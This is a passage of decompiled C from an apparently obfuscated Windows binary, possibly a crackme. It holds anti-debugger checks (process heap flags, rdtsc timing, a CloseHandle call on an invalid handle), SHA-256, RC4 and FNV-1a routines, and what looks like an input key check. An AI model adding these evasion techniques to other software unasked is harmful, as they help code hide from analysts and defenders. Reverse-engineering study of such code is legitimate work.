
// Function: FUN_140001000

undefined * FUN_140001000(void)

{
  return &DAT_14004ced0;
}


// Function: FUN_140001010

void FUN_140001010(longlong param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  undefined *puVar1;
  undefined8 *puVar2;
  undefined8 local_res10;
  undefined8 local_res18;
  undefined8 local_res20;
  
  local_res10 = param_2;
  local_res18 = param_3;
  local_res20 = param_4;
  puVar1 = FUN_14000a7d0(1);
  puVar2 = (undefined8 *)FUN_140001000();
  FUN_14000cce4(*puVar2,(longlong)puVar1,param_1,(undefined4 *)0x0,&local_res10);
  return;
}


// Function: FUN_140001060

void FUN_140001060(void)

{
  longlong lVar1;
  uint uVar2;
  
  if ((ProcessEnvironmentBlock != (void *)0x0) &&
     (lVar1 = *(longlong *)((longlong)ProcessEnvironmentBlock + 0x30), lVar1 != 0)) {
    uVar2 = *(uint *)(lVar1 + 0x74) ^ *(uint *)(lVar1 + 0x70);
    DAT_14004bad0 = (uVar2 | DAT_14004bad0) - (uVar2 & DAT_14004bad0);
  }
  return;
}


// Function: FUN_1400010c0

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_1400010c0(void)

{
  ulonglong uVar1;
  longlong lVar2;
  undefined8 in_RAX;
  uint uVar3;
  undefined4 local_res8;
  
  uVar1 = rdtsc();
  local_res8 = DAT_14004badc;
  uVar3 = 0;
  do {
    local_res8 = local_res8 ^ uVar3;
    uVar3 = uVar3 + 1;
    local_res8 = (local_res8 ^ 0x9e3779b9) + (local_res8 & 0x9e3779b9) * 2;
  } while ((int)uVar3 < 0x40);
  lVar2 = rdtsc();
  _DAT_14004cc60 =
       lVar2 - (CONCAT44((int)((ulonglong)in_RAX >> 0x20),(int)uVar1) | uVar1 & 0xffffffff00000000);
  if (0x40000 < _DAT_14004cc60) {
    DAT_14004bad8 = (DAT_14004bad8 | 0xc0debabe) - (DAT_14004bad8 & 0xc0debabe);
  }
  DAT_14004badc = (local_res8 | DAT_14004badc) - (local_res8 & DAT_14004badc);
  return;
}


// Function: FUN_1400011a0

void FUN_1400011a0(void)

{
  CloseHandle((HANDLE)0xdeadbeef);
  return;
}


// Function: FUN_1400011f0

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_1400011f0(void)

{
  byte bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  byte *pbVar6;
  longlong lVar7;
  uint uVar8;
  
  uVar2 = 0x811c9dc5;
  pbVar6 = &DAT_140047108;
  uVar5 = 0;
  do {
    bVar1 = *pbVar6;
    pbVar6 = pbVar6 + 1;
    uVar2 = ((bVar1 | uVar2) - (bVar1 & uVar2)) * 0x1000193;
    uVar3 = uVar5 & 3;
    uVar4 = (uVar2 - (uVar2 ^ 0xffffffff)) - 1 >> 1;
    uVar5 = uVar5 + 1;
    uVar2 = DAT_14004badc >> (sbyte)(uVar3 << 3);
    uVar2 = (uVar2 | uVar4) - (uVar2 & uVar4);
  } while ((int)uVar5 < 0x10);
  uVar3 = 0x1a4d5c7e;
  lVar7 = 0x18;
  uVar5 = (uVar2 | DAT_14004bae4) - (uVar2 & DAT_14004bae4);
  uVar2 = 0x6f02bc85;
  do {
    uVar4 = (uVar2 ^ uVar3) + (uVar2 & uVar3) * 2;
    uVar3 = uVar4 >> 0x13 | uVar4 * 0x2000;
    uVar2 = (uVar3 | uVar2) - (uVar3 & uVar2);
    uVar3 = (DAT_14004bad8 | uVar4) - (DAT_14004bad8 & uVar4);
    lVar7 = lVar7 + -1;
  } while (lVar7 != 0);
  uVar2 = (uVar2 | uVar3) - (uVar2 & uVar3);
  uVar2 = (uVar5 ^ uVar2) + (uVar2 & uVar5) * 2;
  uVar5 = (_DAT_140047260 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (_UNK_140047264 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (_UNK_140047268 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (_UNK_14004726c ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = (uVar5 * 0x80 ^ uVar5 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar3 = (uVar3 * 0x80 ^ uVar3 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar4 = (uVar4 * 0x80 ^ uVar4 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar8 = (uVar8 * 0x80 ^ uVar8 ^ DAT_14004bad0) + (int)CRYPT_TEA_DELTA;
  uVar5 = uVar5 * 0x80 ^ uVar5 ^ uVar3 * 0x80 ^ uVar3 ^ uVar4 * 0x80 ^ uVar4 ^ uVar8 * 0x80 ^ uVar8;
  DAT_14004bae4 = (uVar5 | uVar2) - (uVar5 & uVar2);
  if (DAT_14004bae4 == 0) {
    DAT_14004bae4 = -0x5a5aa5a6;
  }
  return;
}


// Function: FUN_1400014c0

void FUN_1400014c0(uint *param_1,longlong param_2)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  uint uVar6;
  uint uVar7;
  undefined1 *puVar8;
  uint uVar9;
  longlong lVar10;
  uint *puVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint local_140;
  undefined1 auStack_12a [6];
  uint local_124 [8];
  uint local_104 [5];
  uint local_f0 [50];
  
  puVar8 = (undefined1 *)(param_2 + 2);
  lVar10 = 0x10;
  do {
    uVar1 = CONCAT31(CONCAT21(CONCAT11(puVar8[-2],puVar8[-1]),*puVar8),puVar8[1]);
    *(uint *)(puVar8 + (longlong)(auStack_12a + -param_2)) = uVar1;
    DAT_14004badc = (uVar1 | DAT_14004badc) - (uVar1 & DAT_14004badc);
    puVar8 = puVar8 + 4;
    lVar10 = lVar10 + -1;
  } while (lVar10 != 0);
  lVar10 = 0x30;
  puVar11 = local_f0;
  do {
    uVar1 = *puVar11;
    uVar2 = (uVar1 >> 0x13 | uVar1 << 0xd) ^ (uVar1 >> 0x11 | uVar1 << 0xf) ^ uVar1 >> 10;
    uVar1 = puVar11[-0xd];
    uVar2 = (uVar2 ^ puVar11[-5]) + (uVar2 & puVar11[-5]) * 2;
    uVar1 = (uVar1 >> 0x12 | uVar1 << 0xe) ^ (uVar1 >> 7 | uVar1 << 0x19) ^ uVar1 >> 3;
    uVar1 = (puVar11[-0xe] ^ uVar1) + (uVar1 & puVar11[-0xe]) * 2;
    puVar11[2] = (uVar1 ^ uVar2) + (uVar2 & uVar1) * 2;
    lVar10 = lVar10 + -1;
    puVar11 = puVar11 + 1;
  } while (lVar10 != 0);
  uVar4 = 0;
  lVar10 = 0x40;
  uVar5 = uVar4;
  uVar1 = *param_1;
  uVar2 = param_1[1];
  uVar14 = param_1[2];
  uVar6 = param_1[4];
  uVar3 = param_1[5];
  uVar12 = param_1[6];
  uVar9 = param_1[7];
  local_140 = param_1[3];
  do {
    uVar13 = uVar12;
    uVar12 = uVar3;
    uVar3 = uVar6;
    uVar15 = uVar14;
    uVar14 = uVar2;
    uVar2 = uVar1;
    uVar6 = (uint)uVar5 ^ DAT_14004cc78;
    uVar1 = (DAT_14004cc7c | *(uint *)((longlong)&DAT_14004cc80 + uVar4)) -
            (DAT_14004cc7c & *(uint *)((longlong)&DAT_14004cc80 + uVar4));
    uVar7 = (uVar6 | uVar1) - (uVar6 & uVar1);
    uVar1 = (uVar3 >> 0x19 | uVar3 << 7) ^ (uVar3 >> 0xb | uVar3 << 0x15) ^
            (uVar3 >> 6 | uVar3 << 0x1a);
    uVar1 = (uVar9 ^ uVar1) + (uVar1 & uVar9) * 2;
    uVar6 = ~uVar3 & uVar13 ^ uVar12 & uVar3;
    uVar1 = (uVar1 ^ uVar6) + (uVar6 & uVar1) * 2;
    uVar1 = (uVar1 ^ uVar7) + (uVar7 & uVar1) * 2;
    uVar9 = (*(uint *)(auStack_12a + uVar4 + 2) ^ uVar1) +
            (*(uint *)(auStack_12a + uVar4 + 2) & uVar1) * 2;
    uVar4 = uVar4 + 4;
    uVar1 = (uVar2 >> 0x16 | uVar2 << 10) ^ (uVar2 >> 0xd | uVar2 << 0x13) ^
            (uVar2 >> 2 | uVar2 << 0x1e);
    uVar5 = (ulonglong)((uint)uVar5 + 0x9e3779b9);
    uVar6 = (uVar14 ^ uVar2) & uVar15 ^ uVar14 & uVar2;
    uVar1 = (uVar6 ^ uVar1) + (uVar6 & uVar1) * 2;
    uVar6 = (uVar9 ^ local_140) + (uVar9 & local_140) * 2;
    uVar1 = (uVar1 ^ uVar9) + (uVar1 & uVar9) * 2;
    lVar10 = lVar10 + -1;
    uVar9 = uVar13;
    local_140 = uVar15;
  } while (lVar10 != 0);
  *param_1 = (uVar1 ^ *param_1) + (uVar1 & *param_1) * 2;
  param_1[1] = (param_1[1] ^ uVar2) + (uVar2 & param_1[1]) * 2;
  param_1[2] = (param_1[2] ^ uVar14) + (uVar14 & param_1[2]) * 2;
  param_1[3] = (param_1[3] ^ uVar15) + (uVar15 & param_1[3]) * 2;
  param_1[4] = (param_1[4] ^ uVar6) + (uVar6 & param_1[4]) * 2;
  param_1[5] = (param_1[5] ^ uVar3) + (uVar3 & param_1[5]) * 2;
  param_1[6] = (param_1[6] ^ uVar12) + (uVar12 & param_1[6]) * 2;
  param_1[7] = (param_1[7] ^ uVar13) + (uVar13 & param_1[7]) * 2;
  return;
}


// Function: FUN_140001970

void FUN_140001970(uint *param_1,undefined1 *param_2)

{
  uint uVar1;
  ulonglong uVar3;
  ulonglong uVar2;
  
  uVar3 = *(ulonglong *)(param_1 + 8);
  *(undefined1 *)((ulonglong)param_1[0x1a] + 0x28 + (longlong)param_1) = 0x80;
  uVar1 = param_1[0x1a] + 1;
  uVar2 = (ulonglong)uVar1;
  param_1[0x1a] = uVar1;
  if (0x38 < uVar1) {
    FUN_14001d600((undefined1 (*) [32])(uVar2 + 0x28 + (longlong)param_1),0,
                  (ulonglong)(0x40 - uVar1));
    FUN_1400014c0(param_1,(longlong)(param_1 + 10));
    uVar2 = 0;
    param_1[0x1a] = 0;
  }
  FUN_14001d600((undefined1 (*) [32])(uVar2 + 0x28 + (longlong)param_1),0,
                (ulonglong)(0x38 - (int)uVar2));
  *(char *)((longlong)param_1 + 0x67) = (char)uVar3 * '\b';
  uVar3 = uVar3 & 0x1fffffffffffffff;
  *(char *)(param_1 + 0x18) = (char)(uVar3 >> 0x35);
  *(char *)((longlong)param_1 + 0x61) = (char)(uVar3 >> 0x2d);
  *(char *)((longlong)param_1 + 0x62) = (char)(uVar3 >> 0x25);
  *(char *)((longlong)param_1 + 99) = (char)(uVar3 >> 0x1d);
  *(char *)(param_1 + 0x19) = (char)(uVar3 >> 0x15);
  *(char *)((longlong)param_1 + 0x65) = (char)(uVar3 >> 0xd);
  *(char *)((longlong)param_1 + 0x66) = (char)(uVar3 >> 5);
  FUN_1400014c0(param_1,(longlong)(param_1 + 10));
  uVar1 = *param_1;
  *param_2 = (char)(uVar1 >> 0x18);
  param_2[1] = (char)(uVar1 >> 0x10);
  param_2[2] = (char)(uVar1 >> 8);
  param_2[3] = (char)uVar1;
  uVar1 = param_1[1];
  param_2[4] = (char)(uVar1 >> 0x18);
  param_2[5] = (char)(uVar1 >> 0x10);
  param_2[6] = (char)(uVar1 >> 8);
  param_2[7] = (char)uVar1;
  uVar1 = param_1[2];
  param_2[8] = (char)(uVar1 >> 0x18);
  param_2[9] = (char)(uVar1 >> 0x10);
  param_2[10] = (char)(uVar1 >> 8);
  param_2[0xb] = (char)uVar1;
  uVar1 = param_1[3];
  param_2[0xc] = (char)(uVar1 >> 0x18);
  param_2[0xd] = (char)(uVar1 >> 0x10);
  param_2[0xe] = (char)(uVar1 >> 8);
  param_2[0xf] = (char)uVar1;
  uVar1 = param_1[4];
  param_2[0x10] = (char)(uVar1 >> 0x18);
  param_2[0x11] = (char)(uVar1 >> 0x10);
  param_2[0x12] = (char)(uVar1 >> 8);
  param_2[0x13] = (char)uVar1;
  uVar1 = param_1[5];
  param_2[0x14] = (char)(uVar1 >> 0x18);
  param_2[0x15] = (char)(uVar1 >> 0x10);
  param_2[0x16] = (char)(uVar1 >> 8);
  param_2[0x17] = (char)uVar1;
  uVar1 = param_1[6];
  param_2[0x18] = (char)(uVar1 >> 0x18);
  param_2[0x19] = (char)(uVar1 >> 0x10);
  param_2[0x1a] = (char)(uVar1 >> 8);
  param_2[0x1b] = (char)uVar1;
  uVar1 = param_1[7];
  param_2[0x1c] = (char)(uVar1 >> 0x18);
  param_2[0x1d] = (char)(uVar1 >> 0x10);
  param_2[0x1e] = (char)(uVar1 >> 8);
  param_2[0x1f] = (char)uVar1;
  return;
}


// Function: FUN_140001b60

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */
/* WARNING: Type propagation algorithm not settling */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void FUN_140001b60(longlong param_1,uint param_2,longlong param_3,undefined8 *param_4)

{
  int iVar1;
  int iVar2;
  byte bVar3;
  short sVar4;
  short sVar5;
  short sVar6;
  char cVar7;
  char cVar11;
  undefined8 uVar15;
  int iVar16;
  longlong lVar17;
  int iVar18;
  undefined4 *puVar19;
  ulonglong uVar20;
  ulonglong uVar21;
  ulonglong uVar22;
  ulonglong uVar23;
  ulonglong uVar24;
  byte *pbVar25;
  ulonglong uVar26;
  short sVar27;
  short sVar28;
  uint uVar29;
  uint uVar32;
  uint uVar33;
  uint uVar34;
  short sVar35;
  uint uVar36;
  uint uVar39;
  uint uVar40;
  uint uVar41;
  undefined1 auStack_258 [32];
  byte local_238 [4];
  undefined4 local_234 [62];
  undefined1 auStack_139 [257];
  ulonglong local_38;
  char cVar8;
  char cVar9;
  char cVar10;
  char cVar12;
  char cVar13;
  char cVar14;
  undefined4 uVar30;
  undefined6 uVar31;
  undefined4 uVar37;
  undefined6 uVar38;
  
  local_38 = DAT_14004b040 ^ (ulonglong)auStack_258;
  uVar20 = 0;
  uVar22 = (ulonglong)(int)param_2;
  puVar19 = local_234;
  iVar18 = 8;
  do {
    iVar16 = iVar18 + -8;
    iVar1 = iVar18 + -4;
    iVar2 = iVar18 + 4;
    uVar29 = iVar16 + _DAT_140047220 & _DAT_140047230;
    uVar32 = iVar16 + _UNK_140047224 & _UNK_140047234;
    uVar33 = iVar16 + _UNK_140047228 & _UNK_140047238;
    uVar34 = iVar16 + _UNK_14004722c & _UNK_14004723c;
    uVar36 = iVar1 + _DAT_140047220 & _DAT_140047230;
    uVar39 = iVar1 + _UNK_140047224 & _UNK_140047234;
    uVar40 = iVar1 + _UNK_140047228 & _UNK_140047238;
    uVar41 = iVar1 + _UNK_14004722c & _UNK_14004723c;
    sVar4 = (short)uVar29;
    cVar7 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar29 - (0xff < sVar4);
    sVar4 = (short)(uVar29 >> 0x10);
    sVar27 = CONCAT11((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar29 >> 0x10) - (0xff < sVar4),cVar7)
    ;
    sVar4 = (short)uVar32;
    cVar8 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar32 - (0xff < sVar4);
    sVar4 = (short)(uVar32 >> 0x10);
    uVar30 = CONCAT13((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar32 >> 0x10) - (0xff < sVar4),
                      CONCAT12(cVar8,sVar27));
    sVar4 = (short)uVar33;
    cVar9 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar33 - (0xff < sVar4);
    sVar4 = (short)(uVar33 >> 0x10);
    uVar31 = CONCAT15((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar33 >> 0x10) - (0xff < sVar4),
                      CONCAT14(cVar9,uVar30));
    sVar4 = (short)uVar34;
    cVar10 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar34 - (0xff < sVar4);
    sVar6 = (short)(uVar34 >> 0x10);
    sVar4 = (short)uVar36;
    cVar11 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar36 - (0xff < sVar4);
    sVar4 = (short)(uVar36 >> 0x10);
    sVar35 = CONCAT11((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar36 >> 0x10) - (0xff < sVar4),cVar11
                     );
    sVar4 = (short)uVar39;
    cVar12 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar39 - (0xff < sVar4);
    sVar4 = (short)(uVar39 >> 0x10);
    uVar37 = CONCAT13((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar39 >> 0x10) - (0xff < sVar4),
                      CONCAT12(cVar12,sVar35));
    sVar4 = (short)uVar40;
    cVar13 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar40 - (0xff < sVar4);
    sVar4 = (short)(uVar40 >> 0x10);
    uVar38 = CONCAT15((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar40 >> 0x10) - (0xff < sVar4),
                      CONCAT14(cVar13,uVar37));
    sVar4 = (short)uVar41;
    cVar14 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar41 - (0xff < sVar4);
    sVar28 = (short)(uVar41 >> 0x10);
    sVar4 = (short)((uint)uVar30 >> 0x10);
    sVar5 = (short)((uint6)uVar31 >> 0x20);
    sVar6 = (short)(CONCAT17((0 < sVar6) * (sVar6 < 0x100) * (char)(uVar34 >> 0x10) - (0xff < sVar6)
                             ,CONCAT16(cVar10,uVar31)) >> 0x30);
    puVar19[-1] = CONCAT13((0 < sVar6) * (sVar6 < 0x100) * cVar10 - (0xff < sVar6),
                           CONCAT12((0 < sVar5) * (sVar5 < 0x100) * cVar9 - (0xff < sVar5),
                                    CONCAT11((0 < sVar4) * (sVar4 < 0x100) * cVar8 - (0xff < sVar4),
                                             (0 < sVar27) * (sVar27 < 0x100) * cVar7 -
                                             (0xff < sVar27))));
    sVar4 = (short)((uint)uVar37 >> 0x10);
    sVar5 = (short)((uint6)uVar38 >> 0x20);
    sVar6 = (short)(CONCAT17((0 < sVar28) * (sVar28 < 0x100) * (char)(uVar41 >> 0x10) -
                             (0xff < sVar28),CONCAT16(cVar14,uVar38)) >> 0x30);
    *puVar19 = CONCAT13((0 < sVar6) * (sVar6 < 0x100) * cVar14 - (0xff < sVar6),
                        CONCAT12((0 < sVar5) * (sVar5 < 0x100) * cVar13 - (0xff < sVar5),
                                 CONCAT11((0 < sVar4) * (sVar4 < 0x100) * cVar12 - (0xff < sVar4),
                                          (0 < sVar35) * (sVar35 < 0x100) * cVar11 - (0xff < sVar35)
                                         )));
    uVar29 = iVar18 + _DAT_140047220 & _DAT_140047230;
    uVar32 = iVar18 + _UNK_140047224 & _UNK_140047234;
    uVar33 = iVar18 + _UNK_140047228 & _UNK_140047238;
    uVar34 = iVar18 + _UNK_14004722c & _UNK_14004723c;
    sVar4 = (short)uVar29;
    cVar7 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar29 - (0xff < sVar4);
    sVar4 = (short)(uVar29 >> 0x10);
    sVar28 = CONCAT11((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar29 >> 0x10) - (0xff < sVar4),cVar7)
    ;
    sVar4 = (short)uVar32;
    cVar8 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar32 - (0xff < sVar4);
    sVar4 = (short)(uVar32 >> 0x10);
    uVar30 = CONCAT13((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar32 >> 0x10) - (0xff < sVar4),
                      CONCAT12(cVar8,sVar28));
    sVar4 = (short)uVar33;
    cVar9 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar33 - (0xff < sVar4);
    sVar4 = (short)(uVar33 >> 0x10);
    uVar31 = CONCAT15((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar33 >> 0x10) - (0xff < sVar4),
                      CONCAT14(cVar9,uVar30));
    sVar4 = (short)uVar34;
    cVar10 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar34 - (0xff < sVar4);
    sVar6 = (short)(uVar34 >> 0x10);
    uVar29 = iVar2 + _DAT_140047220 & _DAT_140047230;
    uVar32 = iVar2 + _UNK_140047224 & _UNK_140047234;
    uVar33 = iVar2 + _UNK_140047228 & _UNK_140047238;
    uVar36 = iVar2 + _UNK_14004722c & _UNK_14004723c;
    sVar4 = (short)((uint)uVar30 >> 0x10);
    sVar5 = (short)((uint6)uVar31 >> 0x20);
    sVar6 = (short)(CONCAT17((0 < sVar6) * (sVar6 < 0x100) * (char)(uVar34 >> 0x10) - (0xff < sVar6)
                             ,CONCAT16(cVar10,uVar31)) >> 0x30);
    puVar19[1] = CONCAT13((0 < sVar6) * (sVar6 < 0x100) * cVar10 - (0xff < sVar6),
                          CONCAT12((0 < sVar5) * (sVar5 < 0x100) * cVar9 - (0xff < sVar5),
                                   CONCAT11((0 < sVar4) * (sVar4 < 0x100) * cVar8 - (0xff < sVar4),
                                            (0 < sVar28) * (sVar28 < 0x100) * cVar7 -
                                            (0xff < sVar28))));
    iVar1 = iVar18 + 8;
    sVar4 = (short)uVar29;
    cVar7 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar29 - (0xff < sVar4);
    sVar4 = (short)(uVar29 >> 0x10);
    sVar28 = CONCAT11((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar29 >> 0x10) - (0xff < sVar4),cVar7)
    ;
    sVar4 = (short)uVar32;
    cVar8 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar32 - (0xff < sVar4);
    sVar4 = (short)(uVar32 >> 0x10);
    uVar30 = CONCAT13((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar32 >> 0x10) - (0xff < sVar4),
                      CONCAT12(cVar8,sVar28));
    sVar4 = (short)uVar33;
    cVar9 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar33 - (0xff < sVar4);
    sVar4 = (short)(uVar33 >> 0x10);
    uVar31 = CONCAT15((0 < sVar4) * (sVar4 < 0x100) * (char)(uVar33 >> 0x10) - (0xff < sVar4),
                      CONCAT14(cVar9,uVar30));
    sVar4 = (short)uVar36;
    cVar10 = (0 < sVar4) * (sVar4 < 0x100) * (char)uVar36 - (0xff < sVar4);
    sVar6 = (short)(uVar36 >> 0x10);
    sVar4 = (short)((uint)uVar30 >> 0x10);
    sVar5 = (short)((uint6)uVar31 >> 0x20);
    sVar6 = (short)(CONCAT17((0 < sVar6) * (sVar6 < 0x100) * (char)(uVar36 >> 0x10) - (0xff < sVar6)
                             ,CONCAT16(cVar10,uVar31)) >> 0x30);
    puVar19[2] = CONCAT13((0 < sVar6) * (sVar6 < 0x100) * cVar10 - (0xff < sVar6),
                          CONCAT12((0 < sVar5) * (sVar5 < 0x100) * cVar9 - (0xff < sVar5),
                                   CONCAT11((0 < sVar4) * (sVar4 < 0x100) * cVar8 - (0xff < sVar4),
                                            (0 < sVar28) * (sVar28 < 0x100) * cVar7 -
                                            (0xff < sVar28))));
    puVar19 = puVar19 + 4;
    iVar18 = iVar18 + 0x10;
  } while (iVar1 < 0x100);
  uVar21 = uVar20;
  pbVar25 = local_238;
  uVar23 = uVar20;
  do {
    bVar3 = *pbVar25;
    uVar29 = (uint)uVar21;
    uVar32 = uVar29 + 1;
    uVar21 = (ulonglong)uVar32;
    uVar23 = (ulonglong)
             ((uint)*(byte *)((ulonglong)(uVar29 & 0x1f) + param_3) + (int)uVar23 + (uint)bVar3 &
             0xff);
    *pbVar25 = *(byte *)((longlong)local_234 + (uVar23 - 4));
    *(byte *)((longlong)local_234 + (uVar23 - 4)) = bVar3;
    pbVar25 = pbVar25 + 1;
  } while ((int)uVar32 < 0x100);
  uVar21 = uVar20;
  if (0 < (int)param_2) {
    uVar23 = uVar20;
    uVar24 = uVar20;
    uVar26 = uVar20;
    do {
      uVar24 = (ulonglong)((int)uVar24 + 1U & 0xff);
      uVar15 = uVar23 + 1;
      uVar23 = uVar23 + 1;
      bVar3 = *(byte *)((longlong)local_234 + (uVar24 - 4));
      uVar26 = (ulonglong)((uint)bVar3 + (int)uVar26 & 0xff);
      *(undefined1 *)((longlong)local_234 + (uVar24 - 4)) =
           *(undefined1 *)((longlong)local_234 + (uVar26 - 4));
      *(byte *)((longlong)local_234 + (uVar26 - 4)) = bVar3;
      auStack_139[uVar15] =
           *(byte *)((longlong)local_234 +
                    ((ulonglong)(byte)(*(char *)((longlong)local_234 + (uVar24 - 4)) + bVar3) - 4))
           ^ (auStack_139 + uVar15)[param_1 - ((longlong)auStack_139 + 1U)];
    } while ((longlong)uVar23 < (longlong)uVar22);
    if (((0 < (int)param_2) && (0xf < param_2)) &&
       ((auStack_139 + uVar22 < param_4 ||
        (uVar21 = 0, (longlong)param_4 + (uVar22 - 1) < (ulonglong)((longlong)auStack_139 + 1U)))))
    {
      FUN_14001d9c0(param_4,(undefined8 *)((longlong)auStack_139 + 1),uVar22);
      uVar21 = uVar20;
      do {
        uVar29 = (int)uVar21 + 1;
        uVar21 = (ulonglong)uVar29;
      } while ((int)uVar29 < (int)param_2);
    }
  }
  lVar17 = (longlong)(int)uVar21;
  if (lVar17 < (longlong)uVar22) {
    FUN_14001d9c0((undefined8 *)(lVar17 + (longlong)param_4),
                  (undefined8 *)(auStack_139 + lVar17 + 1),uVar22 - lVar17);
  }
  *(undefined1 *)(uVar22 + (longlong)param_4) = 0;
  return;
}


// Function: FUN_140001d90

/* WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie */

undefined8 FUN_140001d90(byte *param_1)

{
  byte bVar1;
  ulonglong uVar2;
  uint uVar3;
  undefined1 auStack_98 [32];
  byte local_78;
  char local_77;
  char local_76;
  char local_75;
  char local_74;
  char local_73;
  char local_72;
  char local_71;
  char local_70;
  char local_6f;
  char local_6e;
  char local_6d;
  char local_6c;
  char local_6b;
  char local_6a;
  char local_69;
  char local_68;
  char local_67;
  char local_66;
  char local_65;
  char local_64;
  char local_63;
  char local_62;
  char local_61;
  char local_60;
  char local_5f;
  char local_5e;
  char local_5d;
  char local_5c;
  char local_5b;
  char local_5a;
  char local_59;
  char local_58;
  char local_57;
  char local_56;
  ulonglong local_18;
  
  local_18 = DAT_14004b040 ^ (ulonglong)auStack_98;
  if (param_1 != (byte *)0x0) {
    uVar2 = 0xffffffffffffffff;
    do {
      uVar2 = uVar2 + 1;
    } while (param_1[uVar2] != 0);
    if (7 < uVar2) {
      uVar3 = 0x811c9dc5;
      bVar1 = *param_1;
      while (bVar1 != 0) {
        param_1 = param_1 + 1;
        uVar3 = (bVar1 ^ uVar3) * 0x1000193;
        bVar1 = *param_1;
      }
      local_78 = (byte)(uVar3 >> 0x10) ^ (byte)uVar3;
      local_77 = local_78 * 'm' + '9';
      local_76 = local_77 * 'm' + '9';
      local_75 = local_76 * 'm' + '9';
      local_74 = local_75 * 'm' + '9';
      local_73 = local_74 * 'm' + '9';
      local_72 = local_73 * 'm' + '9';
      local_71 = local_72 * 'm' + '9';
      local_70 = local_71 * 'm' + '9';
